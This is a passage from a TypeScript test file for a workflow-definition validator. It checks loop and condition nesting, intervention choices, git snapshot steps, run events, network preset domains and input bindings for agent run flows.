    expect(toLoop).toEqual([`steps.2 (outer).to: "again" must be an earlier step that is not a loop`]);
    expect(errorsOf([review, loop({ maxIterations: 21 })]).length).toBeGreaterThan(0);
    expect(errorsOf([review, loop({ maxIterations: 0 })]).length).toBeGreaterThan(0);
  });

  test("nested loops are accepted, crossing loops rejected", () => {
    const a = { id: "a", name: "A", kind: "prompt", prompt: "a" };
    const b = { id: "b", name: "B", kind: "prompt", prompt: "b" };
    const c = { id: "c", name: "C", kind: "prompt", prompt: "c" };
    const inner = { id: "inner", name: "Inner", kind: "loop", to: "b", maxIterations: 2 };
    expect(errorsOf([a, b, inner, c, { id: "outer", name: "Outer", kind: "loop", to: "a", maxIterations: 2 }])).toEqual([]);
    // Same start is nesting too.
    expect(errorsOf([a, b, { ...inner, to: "a" }, c, { id: "outer", name: "Outer", kind: "loop", to: "a", maxIterations: 2 }])).toEqual([]);
    const crossing = errorsOf([a, b, { ...inner, to: "a" }, c, { id: "outer", name: "Outer", kind: "loop", to: "b", maxIterations: 2 }]);
    expect(crossing).toEqual([`steps.4 (outer).to: this loop's body crosses loop "inner"; loops must be nested or disjoint`]);
  });

  test("value stop refs must sit directly in the body and match the step's outputs", () => {
    const stop = (ref: string) => loop({ stop: { when: "value", ref, is: "truthy" } });
    expect(errorsOf([review, fix, stop("fix.output")])).toEqual([]);
    expect(errorsOf([review, fix, stop("review.structured.approved")])).toEqual([]);
    expect(errorsOf([{ id: "plan", name: "Plan", kind: "prompt", prompt: "p" }, review, fix, stop("plan.output")])[0]).toContain(
      'stop.ref: "plan.output" must reference a step inside this loop\'s body',
    );
    expect(errorsOf([review, fix, stop("review.structured.nope")])[0]).toContain("exposes only structured fields review.structured.approved");
    expect(errorsOf([review, fix, stop("fix.structured.x")])).toEqual([]);
    expect(errorsOf([review, fix, stop("review")])[0]).toContain("must be <stepId>.output or <stepId>.structured.<field>");
    const shell = { id: "check", name: "Check", kind: "shell", command: "true" };
    expect(errorsOf([review, shell, stop("check.structured.x")])[0]).toContain("only prompt/skill/command steps");
    const push = { id: "push", name: "Push", kind: "git_push" };
    expect(errorsOf([review, push, stop("push.output")])[0]).toContain('step "push" has no text output');
    // `fix` is only in the inner loop's body, not directly in the outer one.
    const inner = { id: "inner", name: "Inner", kind: "loop", to: "fix", maxIterations: 2 };
    const nested = errorsOf([review, fix, inner, { id: "outer", name: "Outer", kind: "loop", to: "review", maxIterations: 2, stop: { when: "value", ref: "fix.output", is: "truthy" } }]);
    expect(nested[0]).toContain('step "fix" is inside a nested loop');
  });

  test("github_pr cannot sit in a loop body", () => {
    const steps = [
      { id: "impl", name: "Implement", kind: "prompt", prompt: "go" },
      { id: "push", name: "Push", kind: "git_push" },
      { id: "pr", name: "PR", kind: "github_pr", titleFrom: "impl", bodyFrom: "impl" },
      { id: "again", name: "Again", kind: "loop", to: "impl", maxIterations: 2 },
    ];
    expect(errorsOf(steps)).toEqual(["steps.2 (pr): github_pr cannot run inside a loop (it would open one pull request per iteration)"]);
    expect(errorsOf([...steps.slice(0, 2), steps[3], steps[2]])).toEqual([]);
  });

  test("body steps may reference later body steps' .output only", () => {
    const fixRef = { ...fix, prompt: "fix {{steps.review.output}}" };
    const reviewRef = (prompt: string) => ({ ...review, prompt });
    expect(errorsOf([reviewRef("last fix: {{steps.fix.output}}"), fixRef, loop()])).toEqual([]);
    expect(errorsOf([reviewRef("{{steps.fix.structured}}"), fixRef, loop()])[0]).toContain(
      'references later step "fix" of this loop; only steps.fix.output (previous iteration) is available',
    );
    const after = { id: "after", name: "After", kind: "prompt", prompt: "a" };
    expect(errorsOf([reviewRef("{{steps.after.output}}"), fixRef, loop(), after])[0]).toContain("which is not an earlier step");
    // Enclosing body: a step in the inner loop may reference a later step of the outer body.
    const steps = [
      { id: "plan", name: "Plan", kind: "prompt", prompt: "{{steps.fix.output}}" },
      reviewRef("{{steps.fix.output}}"),
      { id: "inner", name: "Inner", kind: "loop", to: "review", maxIterations: 2 },
      fixRef,
      { id: "outer", name: "Outer", kind: "loop", to: "plan", maxIterations: 2 },
    ];
    expect(errorsOf(steps)).toEqual([]);
    // Outside every loop, forward refs stay invalid.
    expect(errorsOf([{ ...review, prompt: "{{steps.fix.output}}" }, fix]).length).toBe(1);
  });

  test("templateVariables lists loop-back refs, and every listed variable validates", () => {
    const res = validateFlow({ ...baseFlow, steps: [review, fix, loop({ stop: { when: "ask", message: "Again? {{steps.fix.output}}" } })] });
    if (!res.ok) throw new Error(res.errors.join("\n"));
    const vars = templateVariables(res.flow, 0);
    expect(vars).toContainEqual({ path: "steps.fix.output", description: 'Text output of "Fix" (previous iteration; empty on the first)' });
    expect(vars.some((v) => v.path === "steps.fix.structured" || v.path === "steps.again.output")).toBe(false);
    const prompt = vars.map((v) => `{{${v.path}}}`).join(" ");
    expect(validateFlow({ ...res.flow, steps: [{ ...review, prompt }, fix, res.flow.steps[2]] }).ok).toBe(true);
  });

  test("steps after a loop cannot reference the loop step, and templateVariables does not list it", () => {
    const after = (prompt: string) => ({ id: "after", name: "After", kind: "prompt", prompt });
    expect(errorsOf([review, fix, loop(), after("{{steps.again.output}}")])).toEqual([
      `steps.3 (after).prompt: {{steps.again.output}} references loop step "again", which has no output to use`,
    ]);
    const res = validateFlow({ ...baseFlow, steps: [review, fix, loop(), after("x")] });
    if (!res.ok) throw new Error(res.errors.join("\n"));
    const paths = templateVariables(res.flow, 3).map((v) => v.path);
    expect(paths).toContain("steps.fix.output");
    expect(paths.some((p) => p.startsWith("steps.again"))).toBe(false);
  });

  test("ask loop messages are validated templates", () => {
    expect(errorsOf([review, fix, loop({ stop: { when: "ask", message: "{{steps.later.output}}" } })])[0]).toContain("steps.2 (again).stop.message");
  });

  test("isTruthyValue", () => {
    for (const v of [false, null, undefined, 0, "", "  ", "false", " FALSE ", "No", "0", [], {}]) expect(isTruthyValue(v)).toBe(false);
    for (const v of [true, 1, -1, "yes", "true", "approved", "00", [0], { a: 1 }]) expect(isTruthyValue(v)).toBe(true);
  });
});

describe("condition steps", () => {
  const plan = { id: "plan", name: "Plan", kind: "prompt", prompt: "plan" };
  const a = { id: "a", name: "A", kind: "prompt", prompt: "a" };
  const b = { id: "b", name: "B", kind: "prompt", prompt: "b" };
  const c = { id: "c", name: "C", kind: "prompt", prompt: "c" };
  const cond = (extra: Record<string, unknown> = {}) => ({ id: "if1", name: "If", kind: "condition", ref: "steps.plan.output", op: "contains", value: "risky", thenEnd: "a", ...extra });
  const errorsOf = (steps: unknown[]) => {
    const res = validateFlow({ ...baseFlow, steps });
    return res.ok ? [] : res.errors;
  };

  test("maps then/else blocks and accepts nesting inside one branch", () => {
    const res = validateFlow({ ...baseFlow, steps: [plan, cond({ elseEnd: "b" }), a, b, c] });
    if (!res.ok) throw new Error(res.errors.join("\n"));
    expect(conditionBranches(res.flow)).toEqual(new Map([[1, { thenEnd: 2, elseEnd: 3 }]]));
    const inner = { id: "if2", name: "If 2", kind: "condition", ref: "inputs.issue.title", op: "truthy", thenEnd: "b" };
    expect(errorsOf([plan, cond({ thenEnd: "b" }), inner, a, b, c])).toEqual([]);
  });

  test("thenEnd must be a later step, elseEnd a step after it", () => {
    expect(errorsOf([plan, a, cond()])).toContain(`steps.2 (if1).thenEnd: "a" must be a later step`);
    expect(errorsOf([plan, cond({ thenEnd: "b", elseEnd: "a" }), a, b])).toContain(`steps.1 (if1).elseEnd: "a" must be a step after "b"`);
  });

  test("value goes with the comparing ops only", () => {
    expect(errorsOf([plan, cond({ value: undefined }), a])).toContain(`steps.1 (if1).value: "contains" needs a value to compare with`);
    expect(errorsOf([plan, cond({ op: "truthy" }), a])).toContain(`steps.1 (if1).value: "truthy" takes no value`);
  });

  test("ref must be an earlier value; conditions themselves have none", () => {
    expect(errorsOf([plan, cond({ ref: "steps.a.output" }), a])[0]).toContain("which is not an earlier step");
    expect(errorsOf([plan, cond({ ref: "{{steps.plan.output}}" }), a])[0]).toContain("must be a template path");
    const later = { id: "later", name: "Later", kind: "prompt", prompt: "{{steps.if1.output}}" };
    expect(errorsOf([plan, cond(), a, later])[0]).toContain(`references condition step "if1", which has no output to use`);
  });

  test("branches must nest inside one branch of an enclosing condition", () => {
    const inner = { id: "if2", name: "If 2", kind: "condition", ref: "inputs.issue.title", op: "truthy", thenEnd: "b" };
    expect(errorsOf([plan, cond(), inner, a, b])).toContain(
      `steps.2 (if2): its branches run past the then branch of condition "if1" it starts in; nest them inside one branch`,
    );
  });

  test("branches and loop bodies must nest or be disjoint", () => {
    const loopTo = (to: string) => ({ id: "again", name: "Again", kind: "loop", to, maxIterations: 2 });
    // Loop inside the then-block; condition inside a loop body.
    expect(errorsOf([plan, cond({ thenEnd: "again" }), a, loopTo("a"), b])).toEqual([]);
    expect(errorsOf([plan, cond(), a, loopTo("plan")])).toEqual([]);
    expect(errorsOf([plan, cond({ thenEnd: "b" }), a, b, loopTo("b")])).toContain(
      `steps.1 (if1): its branches cross the body of loop "again"; branches and loop bodies must nest or be disjoint`,
    );
  });

  test("steps outside a branch cannot read steps inside it", () => {
    const after = { id: "after", name: "After", kind: "prompt", prompt: "{{steps.a.output}}" };
    expect(errorsOf([plan, cond(), a, after])[0]).toContain(`references step "a" inside a branch of condition "if1" that does not contain this step`);
    const inElse = { id: "b", name: "B", kind: "prompt", prompt: "{{steps.a.output}}" };
    expect(errorsOf([plan, cond({ elseEnd: "b" }), a, inElse]).length).toBeGreaterThan(0);
    const inThen = { id: "a2", name: "A2", kind: "prompt", prompt: "{{steps.a.output}}" };
    expect(errorsOf([plan, cond({ thenEnd: "a2" }), a, inThen])).toEqual([]);
    const def = validateFlow({ ...baseFlow, steps: [plan, cond(), a, c] });
    if (!def.ok) throw new Error(def.errors.join("\n"));
    expect(templateVariables(def.flow, 3).map((v) => v.path)).not.toContain("steps.a.output");
  });

  test("github_pr needs a push that always runs before it", () => {
    const steps = (pushInBranch: boolean) => [
      plan,
      { id: "commit", name: "Commit", kind: "git_commit", messageFrom: "plan" },
      cond({ thenEnd: "push" }),
      ...(pushInBranch ? [] : [a]),
      { id: "push", name: "Push", kind: "git_push" },
      { id: "pr", name: "PR", kind: "github_pr", titleFrom: "plan", bodyFrom: "plan" },
    ];
    expect(errorsOf(steps(true))).toContain(
      "steps.4 (pr): github_pr requires a git_push that always runs before it, not one inside a condition branch that does not contain it",
    );
  });

  test("conditionHolds compares trimmed text, searches it, or tests truthiness", () => {
    expect(conditionHolds("equals", " fix\n", "fix")).toBe(true);
    expect(conditionHolds("not_equals", "fix", "fix")).toBe(false);
    expect(conditionHolds("contains", { files: ["a.ts"] }, "a.ts")).toBe(true);
    expect(conditionHolds("not_contains", "abc", "B")).toBe(true);
    expect(conditionHolds("truthy", "no")).toBe(false);
    expect(conditionHolds("falsy", undefined)).toBe(true);
    expect(conditionHolds("equals", undefined, "")).toBe(true);
    expect(conditionHolds("equals", 3, "3")).toBe(true);
  });
});

describe("intervention choices", () => {
  const choices = [
    { id: "approve", label: "Approve" },
    { id: "fix", label: "Fix" },
  ];
  const gate = (extra: Record<string, unknown> = {}) => ({ id: "gate", name: "Review", kind: "intervention", choices, ...extra });
  const fix = { id: "fix", name: "Fix", kind: "prompt", prompt: "fix" };
  const cond = (extra: Record<string, unknown> = {}) => ({ id: "if1", name: "If", kind: "condition", ref: "steps.gate.structured.choice", op: "equals", value: "fix", thenEnd: "fix", ...extra });
  const errorsOf = (steps: unknown[]) => {
    const res = validateFlow({ ...baseFlow, steps });
    return res.ok ? [] : res.errors;
  };

  test("accepts a condition comparing the pick with equals / not_equals", () => {
    expect(errorsOf([gate(), cond(), fix])).toEqual([]);
    expect(errorsOf([gate(), cond({ op: "not_equals", value: "approve" }), fix])).toEqual([]);
  });

  test("choice ids are unique and there are 2 to 8 choices", () => {
    expect(errorsOf([gate({ choices: [choices[0], { id: "approve", label: "Again" }] })])).toContain(`steps.0 (gate).choices[1]: duplicate choice id "approve"`);
    expect(errorsOf([gate({ choices: [choices[0]] })]).some((e) => e.includes("list at least two choices"))).toBe(true);
    const many = Array.from({ length: 9 }, (_, i) => ({ id: `c${i}`, label: `C${i}` }));
    expect(errorsOf([gate({ choices: many })]).some((e) => e.includes("at most 8 choices"))).toBe(true);
    expect(errorsOf([gate({ choices: [choices[0], { id: "Fix!", label: "Fix" }] })]).length).toBeGreaterThan(0);
  });

  test("a gate exposes only structured.choice, and only with choices", () => {
    expect(errorsOf([gate(), cond({ ref: "steps.gate.structured.other", op: "truthy", value: undefined }), fix])[0]).toContain(
      `intervention "gate" exposes only steps.gate.structured.choice`,
    );
    expect(errorsOf([gate({ choices: undefined }), cond({ op: "truthy", value: undefined }), fix])[0]).toContain(`intervention "gate" has no structured output`);
    const prompt = { id: "after", name: "After", kind: "prompt", prompt: "{{steps.gate.structured}}" };
    expect(errorsOf([gate(), prompt])[0]).toContain(`intervention "gate" exposes only steps.gate.structured.choice`);
    expect(errorsOf([gate(), { ...prompt, prompt: "Picked {{steps.gate.structured.choice}}" }])).toEqual([]);
  });

  test("a condition on the pick compares with a declared choice using equals / not_equals", () => {
    expect(errorsOf([gate(), cond({ value: "redo" }), fix])).toContain(`steps.1 (if1).value: value "redo" is not a choice of "gate" (approve, fix)`);
    expect(errorsOf([gate(), cond({ op: "contains" }), fix])).toContain(`steps.1 (if1).op: a choice of "gate" can only be compared with equals or not_equals`);
  });

  test("a condition cannot read a gate inside a branch that does not contain it", () => {
    const outer = { id: "if0", name: "If 0", kind: "condition", ref: "inputs.issue.title", op: "truthy", thenEnd: "gate" };
    const errors = errorsOf([outer, gate(), cond(), fix]);
    expect(errors[0]).toContain(`references step "gate" inside a branch of condition "if0" that does not contain this step`);
  });

  test("templateVariables lists the pick of gates with choices", () => {
    const res = validateFlow({ ...baseFlow, steps: [gate(), { id: "plain", name: "Plain", kind: "intervention" }, fix] });
    if (!res.ok) throw new Error(res.errors.join("\n"));
    const vars = templateVariables(res.flow, 2);
    expect(vars).toContainEqual({ path: "steps.gate.structured.choice", description: `Choice picked at "Review" (approve | fix)` });
    expect(vars.some((v) => v.path.startsWith("steps.plain.structured"))).toBe(false);
  });

  test("events carry the offered choices and the pick", () => {
    const base = { runId: "r1", seq: 1, ts: 1, stepId: "gate" };
    const request = { ...base, type: "intervention.request", payload: { requestId: "q", message: "", sessions: [], choices } };
    expect(RunEvent.parse(request)).toEqual(request as never);
    const resolved = { ...base, type: "intervention.resolved", payload: { requestId: "q", action: "continue", choice: "fix" } };
    expect(RunEvent.parse(resolved)).toEqual(resolved as never);
  });
});

describe("git_snapshot steps", () => {
  const impl = { id: "impl", name: "Implement", kind: "prompt", prompt: "go" };
  const snap = { id: "snap", name: "Snapshot", kind: "git_snapshot" };
  const review = (prompt: string) => ({ id: "review", name: "Review", kind: "prompt", prompt });
  const errorsOf = (steps: unknown[], extra: Record<string, unknown> = {}) => {
    const res = validateFlow({ ...baseFlow, ...extra, steps });
    return res.ok ? [] : res.errors;
  };

  test("defaults since to previous and works with direct isolation", () => {
    const res = validateFlow({ ...baseFlow, workspace: { ...baseFlow.workspace, isolation: "direct" }, steps: [impl, snap] });
    if (!res.ok) throw new Error(res.errors.join("\n"));
    expect(res.flow.steps[1]).toMatchObject({ kind: "git_snapshot", since: "previous" });
    expect(isActionStep(res.flow.steps[1]!)).toBe(false);
  });

  test("needs a writable local_path or github_repo workspace outside pull request flows", () => {
    expect(errorsOf([impl, snap], { workspace: { ...baseFlow.workspace, access: "ro" } })).toEqual([
      'steps.1 (snap): git_snapshot requires a local_path or github_repo workspace with access "rw"',
    ]);
    expect(errorsOf([snap], { inputs: [], workspace: { kind: "github_checkout" } })).toContain(
      'steps.0 (snap): git_snapshot requires a local_path or github_repo workspace with access "rw"',
    );
    expect(errorsOf([impl, snap], { workspace: { kind: "github_repo", repo: "acme/widget" } })).toEqual([]);
    expect(errorsOf([impl, snap], { workspace: { kind: "github_repo", repo: "acme/widget", access: "ro" } })).toEqual([
      'steps.1 (snap): git_snapshot requires a local_path or github_repo workspace with access "rw"',
    ]);
    const pr = validateFlow({ ...prFlow, steps: [...prFlow.steps, snap] });
    expect(pr.ok ? [] : pr.errors).toContain("steps.1 (snap): flows with a pull request input cannot contain git_snapshot steps");
  });

  test("templates may read the snapshot's fields, and only those", () => {
    expect(errorsOf([impl, snap, review("Review {{steps.snap.structured.diffPath}} ({{steps.snap.structured.files}})")])).toEqual([]);
    const bad = errorsOf([impl, snap, review("{{steps.snap.structured.bogus}}")]);
    expect(bad[0]).toContain('step "snap" exposes only structured fields steps.snap.structured.tree, steps.snap.structured.base');
    const cond = { id: "if1", name: "If", kind: "condition", ref: "steps.snap.structured.changed", op: "truthy", thenEnd: "review" };
    expect(errorsOf([impl, snap, cond, review("r")])).toEqual([]);
  });

  test("a loop can stop on structured.changed", () => {
    const loop = (ref: string) => ({ id: "again", name: "Again", kind: "loop", to: "snap", maxIterations: 3, stop: { when: "value", ref, is: "falsy" } });
    expect(errorsOf([impl, snap, review("r"), loop("snap.structured.changed")])).toEqual([]);
    expect(errorsOf([impl, snap, review("r"), loop("snap.structured.files")])[0]).toContain('git_snapshot "snap" can stop a loop only on snap.structured.changed');
    expect(errorsOf([impl, snap, review("r"), loop("snap.output")])[0]).toContain('step "snap" has no text output');
  });

  test("templateVariables lists the snapshot fields", () => {
    const res = validateFlow({ ...baseFlow, steps: [impl, snap, review("r")] });
    if (!res.ok) throw new Error(res.errors.join("\n"));
    const paths = templateVariables(res.flow, 2).map((v) => v.path);
    for (const f of ["tree", "base", "since", "diffPath", "files", "fileCount", "changed"]) expect(paths).toContain(`steps.snap.structured.${f}`);
  });
});

describe("RunEvent", () => {
  test("parses run.name and rejects an empty or oversized name", () => {
    const base = { runId: "r1", seq: 1, ts: 1 };
    expect(RunEvent.parse({ ...base, type: "run.name", payload: { name: "Boot fix" } }).payload).toEqual({ name: "Boot fix" });
    expect(RunEvent.safeParse({ ...base, type: "run.name", payload: { name: "" } }).success).toBe(false);
    expect(RunEvent.safeParse({ ...base, type: "run.name", payload: { name: "x".repeat(120) } }).success).toBe(true);
    expect(RunEvent.safeParse({ ...base, type: "run.name", payload: { name: "x".repeat(121) } }).success).toBe(false);
  });

  test("step.input takes known fields up to the text limit, and stepInputField cuts to it", () => {
    const parse = (fields: unknown) => RunEvent.safeParse({ runId: "r1", seq: 1, ts: 1, stepId: "a", type: "step.input", payload: { fields } }).success;
    expect(stepInputField("prompt", "short")).toEqual({ name: "prompt", text: "short" });
    const full = "x".repeat(STEP_INPUT_MAX_CHARS);
    expect(stepInputField("prompt", full)).toEqual({ name: "prompt", text: full });
    const cut = stepInputField("prompt", `${full}y`);
    expect(cut).toEqual({ name: "prompt", text: full, fullLength: STEP_INPUT_MAX_CHARS + 1 });
    expect(parse([cut])).toBe(true);
    // An emoji across the limit is dropped whole.
    expect(stepInputField("body", `${full.slice(1)}😀`).text).toBe(full.slice(1));
    expect(parse([{ name: "prompt", text: `${full}y` }])).toBe(false);
    expect(parse([{ name: "env", text: "x" }])).toBe(false);
    expect(parse([])).toBe(false);
  });

  test("parses loop.repeat, skipped finishes and iteration starts", () => {
    const base = { runId: "r1", seq: 1, ts: 1, stepId: "again" };
    const repeat = { ...base, type: "loop.repeat", payload: { toStepId: "review", iteration: 2, maxIterations: 3, stepIds: ["review", "fix"] } };
    expect(RunEvent.parse(repeat)).toEqual(repeat as never);
    expect(RunEvent.safeParse({ ...base, type: "step.finished", payload: { status: "skipped" } }).success).toBe(true);
    expect(RunEvent.safeParse({ ...base, type: "step.started", payload: { iteration: 2 } }).success).toBe(true);
    expect(RunEvent.safeParse({ ...base, type: "step.started", payload: { iteration: 1 } }).success).toBe(false);
  });
});

describe("NETWORK_PRESETS", () => {
  // A preset entry the allowlist rejects would fail flow validation on save, and renderSquidConf at sandbox creation.
  test("every preset domain is a valid allowlist entry", () => {
    for (const [key, preset] of Object.entries(NETWORK_PRESETS)) {
      for (const domain of preset.domains) expect({ key, domain, valid: DOMAIN_RE.test(domain) }).toEqual({ key, domain, valid: true });
    }
  });
});

describe("input bindings", () => {
  const paramFlow = {
    name: "params",
    inputs: [
      { key: "repo", label: "Repo", type: "path", required: false, default: "/repos/a" },
      { key: "model", label: "Model", type: "model", required: false },
      { key: "size", label: "Size", type: "select", required: false, options: [{ value: "2" }, { value: "4", label: "Big" }] },
      { key: "labels", label: "Labels", type: "text", required: false },
      { key: "fresh", label: "Fresh", type: "boolean", required: false },
      { key: "minutes", label: "Timeout", type: "number", required: false },
      { key: "issue", label: "Issue", type: "github_issue", required: false },
    ],
    workspace: { kind: "local_path", path: "/repos/main" },
    harness: { id: "omp", model: "anthropic/claude-sonnet-4-5" },
    bindings: {
      "workspace.path": "repo",
      "harness.model": "model",
      "harness.modelRoles.slow": "model",
      "sandbox.cpus": "size",
      runnerLabels: "labels",
    },
    steps: [
      { id: "impl", name: "Implement", kind: "prompt", prompt: "go", bindings: { freshSession: "fresh", timeoutSec: "minutes" } },
      { id: "again", name: "Again", kind: "loop", to: "impl", maxIterations: 2, bindings: { maxIterations: "size" } },
    ],
  };
  const errorsOf = (flow: unknown): string[] => {
    const res = validateFlow(flow);
    return res.ok ? [] : res.errors;
  };
  const parsed = (flow: unknown): FlowDefinition => {
    const res = validateFlow(flow);
    if (!res.ok) throw new Error(res.errors.join("\n"));
    return res.flow;
  };

  test("accepts flow and step bindings across the table", () => {
    const flow = parsed(paramFlow);
    expect(flow.bindings).toEqual(paramFlow.bindings);
    expect(flow.steps[0]!.bindings).toEqual({ freshSession: "fresh", timeoutSec: "minutes" });
    expect(
      errorsOf({
        ...paramFlow,
        inputs: [
          ...paramFlow.inputs,
          { key: "pick", label: "Pick", type: "select", required: false, options: [{ value: "worktree" }] },
          { key: "allow", label: "Allow", type: "text", required: false, default: "example.com, .npmjs.org" },
          { key: "image", label: "Image", type: "text", required: false, default: "orch/custom:1" },
        ],
        bindings: {
          ...paramFlow.bindings,
          "workspace.isolation": "pick",
          "sandbox.network.allow": "allow",
          "sandbox.image": "image",
          "harness.smolModel": "model",
        },
      }),
    ).toEqual([]);
  });

  test("rejects unknown fields, undeclared and GitHub inputs, incompatible types and fields the step or workspace lacks", () => {
    const only = (bindings: Record<string, string>) => errorsOf({ ...paramFlow, bindings });
    expect(only({ "sandbox.provider": "labels" })).toEqual(["bindings.sandbox.provider: not a field inputs can set"]);
    expect(only({ "harness.model": "nope" })).toEqual(['bindings.harness.model: references undeclared input "nope"']);
    expect(only({ "sandbox.image": "issue" })).toEqual(['bindings.sandbox.image: github_issue input "issue" cannot set flow fields']);
    expect(only({ "harness.model": "fresh" })).toEqual(["bindings.harness.model: a boolean input cannot set Model (use model or select)"]);
    expect(only({ "harness.modelRoles.smol": "model" })).toEqual(["bindings.harness.modelRoles.smol: bind harness.smolModel instead"]);

    expect(
      errorsOf({
        ...prFlow,
        inputs: [...prFlow.inputs, { key: "dir", label: "Dir", type: "path", required: false }],
        bindings: { "workspace.path": "dir" },
      }),
    ).toEqual(["bindings.workspace.path: only local_path workspaces have this field"]);
    expect(
      errorsOf({
        ...paramFlow,
        bindings: undefined,
        steps: [{ id: "sh", name: "Sh", kind: "shell", command: "ls", bindings: { freshSession: "fresh" } }],
      }),
    ).toEqual(["steps.0 (sh).bindings.freshSession: shell steps have no bindable freshSession"]);
    expect(
      errorsOf({
        ...paramFlow,
        bindings: undefined,
        steps: [
          { id: "impl", name: "Impl", kind: "prompt", prompt: "go" },
          { id: "check", name: "Check", kind: "condition", ref: "steps.impl.output", op: "truthy", thenEnd: "fix", bindings: { value: "labels" } },
          { id: "fix", name: "Fix", kind: "prompt", prompt: "fix" },
        ],
      }),
    ).toEqual(['steps.1 (check).bindings.value: "truthy" takes no value']);
  });

  test("select option values cannot be padded with whitespace (run values are trimmed, so they could never match)", () => {
    const withSizeOptions = (options: { value: string }[]) =>
      errorsOf({ ...paramFlow, inputs: paramFlow.inputs.map((i) => (i.key === "size" ? { ...i, options } : i)) });
    expect(withSizeOptions([{ value: " 2 " }, { value: "4" }])).toEqual([
      "inputs.2.options.0.value: option values cannot start or end with whitespace",
    ]);
    expect(withSizeOptions([{ value: "2" }, { value: "  " }])).toEqual([
      "inputs.2.options.1.value: option values cannot start or end with whitespace",
    ]);
  });

  test("every select option must yield a valid flow, including the pull request rules", () => {
    const wide = errorsOf({
      ...paramFlow,
      inputs: [...paramFlow.inputs, { key: "net", label: "Net", type: "select", required: false, options: [{ value: "allowlist" }, { value: "wide" }] }],
      bindings: { "sandbox.network.mode": "net" },
    });
    expect(wide).toHaveLength(1);
    expect(wide[0]).toStartWith('bindings.sandbox.network.mode: with option "wide" of input "net": sandbox.network.mode: ');

    expect(
      errorsOf({
        ...prFlow,
        inputs: [...prFlow.inputs, { key: "net", label: "Net", type: "select", required: false, options: [{ value: "gateway_only" }, { value: "open" }] }],
        bindings: { "sandbox.network.mode": "net" },
      }),
    ).toEqual([
      'bindings.sandbox.network.mode: with option "open" of input "net": sandbox.network.mode: flows with a pull request input cannot use "open"',
    ]);

    // A rule outside the bound field is reported on the binding too.
    expect(
      errorsOf({
        ...paramFlow,
        inputs: [...paramFlow.inputs, { key: "iso", label: "Iso", type: "select", required: false, options: [{ value: "worktree" }, { value: "direct" }] }],
        bindings: { "workspace.isolation": "iso" },
        steps: [
          { id: "msg", name: "Msg", kind: "prompt", prompt: "write" },
          { id: "commit", name: "Commit", kind: "git_commit", messageFrom: "msg" },
        ],
      }),
    ).toEqual([
      'bindings.workspace.isolation: with option "direct" of input "iso": steps.1 (commit): git_commit requires workspace isolation "worktree" (or a github_repo workspace) with access "rw"',
    ]);
  });

  test("flowBindings reads own field values only: an unset `constructor` role is undefined, not Object's constructor", () => {
    const flow = parsed({
      ...paramFlow,
      harness: { id: "omp", model: "anthropic/claude-sonnet-4-5", modelRoles: { slow: "openai/gpt-5" } },
      bindings: { "harness.modelRoles.constructor": "model", "harness.modelRoles.slow": "model" },
    });
    const byPath = new Map(flowBindings(flow).map((b) => [b.path, b.value]));
    expect(byPath.has("harness.modelRoles.constructor")).toBe(true);
    expect(byPath.get("harness.modelRoles.constructor")).toBeUndefined();
    expect(byPath.get("harness.modelRoles.slow")).toBe("openai/gpt-5");
  });

  test("defaults must yield a valid flow; step binding errors land on the step", () => {
    expect(
      errorsOf({ ...paramFlow, inputs: paramFlow.inputs.map((i) => (i.key === "repo" ? { ...i, default: "repos/a" } : i)) }),
    ).toEqual(["inputs.0.default: default must be an absolute path"]);
    expect(
      errorsOf({
        ...paramFlow,
        inputs: [...paramFlow.inputs, { key: "dir", label: "Dir", type: "text", required: false, default: "repos/b" }],
        bindings: { "workspace.path": "dir" },
      }),
    ).toEqual(['bindings.workspace.path: with default "repos/b" of input "dir": workspace.path: workspace.path must be absolute']);

    const negative = errorsOf({ ...paramFlow, inputs: paramFlow.inputs.map((i) => (i.key === "minutes" ? { ...i, default: -5 } : i)) });
    expect(negative).toHaveLength(1);
    expect(negative[0]).toStartWith('steps.0 (impl).bindings.timeoutSec: with default -5 of input "minutes": steps.0.timeoutSec: ');
  });

  test("materializeFlow writes converted values, keeps fields of empty inputs and drops the bindings", () => {
    const flow = parsed(paramFlow);
    const res = materializeFlow(flow, {
      repo: "/repos/b",
      model: "openai/gpt-5",
      size: "4",
      labels: "gpu, big\nlinux",
      fresh: true,
      minutes: 60,
      issue: null,
    });
    if (!res.ok) throw new Error(res.errors.join("\n"));
    expect(res.flow.workspace).toMatchObject({ kind: "local_path", path: "/repos/b" });
    expect(res.flow.harness).toEqual({ id: "omp", model: "openai/gpt-5", modelRoles: { slow: "openai/gpt-5" } });
    expect(res.flow.sandbox.cpus).toBe(4);
    expect(res.flow.runnerLabels).toEqual(["gpu", "big", "linux"]);
    expect(res.flow.steps[0]).toMatchObject({ freshSession: true, timeoutSec: 60 });
    expect(res.flow.steps[1]).toMatchObject({ maxIterations: 4 });
    expect(res.flow.bindings).toBeUndefined();
    expect(res.flow.steps.map((s) => s.bindings)).toEqual([undefined, undefined]);
    expect(flow.bindings).toEqual(paramFlow.bindings); // the source flow is untouched

    const empty = materializeFlow(flow, { repo: "", model: "", size: "", labels: "", fresh: "", minutes: "", issue: null });
    if (!empty.ok) throw new Error(empty.errors.join("\n"));
    expect(empty.flow.workspace).toMatchObject({ path: "/repos/main" });
    expect(empty.flow.harness).toEqual({ id: "omp", model: "anthropic/claude-sonnet-4-5" });
    // Unset stays unset: the runner's default applies.
    expect(empty.flow.sandbox).toEqual({ provider: "docker", image: DEFAULT_SANDBOX_IMAGE, network: { mode: "gateway_only", allow: [] } });
    expect(empty.flow.steps[0]).toMatchObject({ freshSession: false, timeoutSec: 1800 });
  });

  test("materializeFlow reports values that break the flow as inputs.<key> errors", () => {
    const flow = parsed(paramFlow);
    const res = materializeFlow(flow, { repo: "relative", minutes: -1 });
    expect(res.ok).toBe(false);
    if (res.ok) return;
    expect(res.errors).toHaveLength(2);
    expect(res.errors).toContain("inputs.repo: workspace.path: workspace.path must be absolute");
    expect(res.errors.find((e) => e.startsWith("inputs.minutes: steps.0.timeoutSec: "))).toBeDefined();
  });

  test("parseInputValue parses each value type and falls back to the default", () => {
    const num: ValueInputDef = { key: "n", label: "N", type: "number", required: false, default: 3 };
    expect(parseInputValue(num, " 4.5 ")).toEqual({ ok: true, value: 4.5 });
    expect(parseInputValue(num, "")).toEqual({ ok: true, value: 3 });
    expect(parseInputValue(num, "four")).toEqual({ ok: false, error: "must be a number" });
    const bool: ValueInputDef = { key: "b", label: "B", type: "boolean", required: false };
    expect(parseInputValue(bool, "true")).toEqual({ ok: true, value: true });
    expect(parseInputValue(bool, "false")).toEqual({ ok: true, value: false });
    expect(parseInputValue(bool, "yes")).toEqual({ ok: false, error: "must be true or false" });
